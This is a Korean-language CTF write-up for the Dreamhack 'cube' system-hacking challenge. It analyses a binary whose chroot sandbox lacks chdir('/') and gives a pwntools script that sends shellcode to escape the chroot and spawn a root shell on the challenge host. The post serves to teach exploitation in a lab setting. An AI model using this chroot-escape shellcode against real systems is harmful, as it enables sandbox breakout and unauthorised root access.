---
title: "[Dreamhack] cube Write-Up"
date: 2026-12-04 20:35:00 +0900
categories: [CTF / Wargame, System Hacking]
tags: [dreamhack, system-hacking, chroot, shellcode, writeup]
toc: true
---

> `chroot` 이후 `chdir("/")`가 없는 점을 이용해 작업 디렉토리(`cwd`)를 루트로 올려 탈출하는 쉘코드 문제입니다. (원본 작성일: 2026-11-16)

## 1. 문제 정보

| 항목 | 내용 |
| :--- | :--- |
| **플랫폼** | Dreamhack |
| **URL** | <https://dreamhack.io/wargame/challenges/216> |
| **분야** | System Hacking |
| **문제 내용** | 루트 권한으로 실행되는 서비스를 찾았습니다. 그러나, 큐브 안에 갇혀서 빠져나올 수가 없습니다. 큐브를 탈출하고 플래그를 획득하세요! |

---

## 2. 분석

### 파일 및 보호기법 확인

압축을 풀어 보니 `cube`(8.41KB)와 `.DS_Store` 파일이 들어 있었다. `.DS_Store`는 macOS 폴더 보기 설정 파일이라 관계없고, 소스 코드 없이 바이너리(`cube`)만 제공되었다.

```bash
$ file cube
cube: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=22910abbbc1227845c56bd087ec2dccd78ae7a1e, not stripped

$ checksec --file=cube
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

### 바이너리 분석 (Ghidra)

Ghidra로 `cube`의 `main` 함수를 디컴파일한 결과는 다음과 같다.

```c
undefined8 main(void)
{
  code *__buf;
  EVP_PKEY_CTX *ctx;

  ctx = (EVP_PKEY_CTX *)0x0;
  __buf = mmap((void *)0x0,0x400,7,0x22,-1,0);
  init(ctx);
  sandbox();
  printf("Give me shellcode: ");
  read(0,__buf,0x50);
  (*__buf)();
  return 0;
}
```

- `mmap`으로 `0x400`(1KB) 크기의 메모리를 권한 `7`(R+W+X)로 할당받는다. NX가 켜져 있어도 실행 권한이 직접 부여된 메모리이므로 막히지 않는다.
- `read(0, __buf, 0x50)`으로 최대 `0x50`(80)바이트의 쉘코드를 입력받은 뒤 그대로 호출한다.

입력받기 전에 호출하는 `sandbox()` 함수는 다음과 같다.

```c
void sandbox(void)
{
  chroot("/home/cube/cube_box");
  return;
}
```

- `chroot("/home/cube/cube_box")`는 프로세스의 최상위 루트를 `/home/cube/cube_box`로 제한하지만, 현재 작업 디렉토리(`cwd`)는 바꾸지 않는다.
- 보통은 `chroot` 바로 뒤에 `chdir("/")`를 호출해 `cwd`도 안으로 옮기지만, `sandbox`에는 `chdir("/")`가 없어 `cwd`가 `cube_box` 밖에 그대로 남아 있다.

---

## 3. 익스플로잇 / 풀이

1. `cwd`가 이미 `cube_box` 밖에 있으므로 `chdir("../../../")`로 상위 디렉토리를 타고 올라가 원래의 최상위 루트에 도달한다.
2. 서비스가 `root` 권한으로 실행되므로 `chroot(".")`를 호출해 현재 `cwd`(원래 루트)를 다시 프로세스의 최상위 루트로 지정한다.
3. `execve("/bin/sh", 0, 0)`으로 쉘을 실행한다.

```python
from pwn import *

context.binary = ELF("./cube")

p = remote("host3.dreamhack.games", 18239)

payload = asm(
    shellcraft.chdir("../../../")
    + shellcraft.chroot(".")
    + shellcraft.execve("/bin/sh", 0, 0)
)

p.sendafter(b"shellcode: ", payload)
p.interactive()
```

---

## 4. 실행 결과

코드를 실행해 쉘을 획득한 뒤 `id`로 `root` 권한을, `ls`로 원래의 최상위 루트로 탈출했음을 확인했다.

![쉘 획득 및 루트 권한 확인](/assets/img/posts/dreamhack-cube-writeup/image6.png)

`/home/cube` 디렉토리에서 `flag` 파일을 확인했다.

![flag 파일 위치 확인](/assets/img/posts/dreamhack-cube-writeup/image7.png)

### Flag (마우스를 올리면 확인 가능)

![획득한 Flag](/assets/img/posts/dreamhack-cube-writeup/image8.png){: .flag-spoiler }
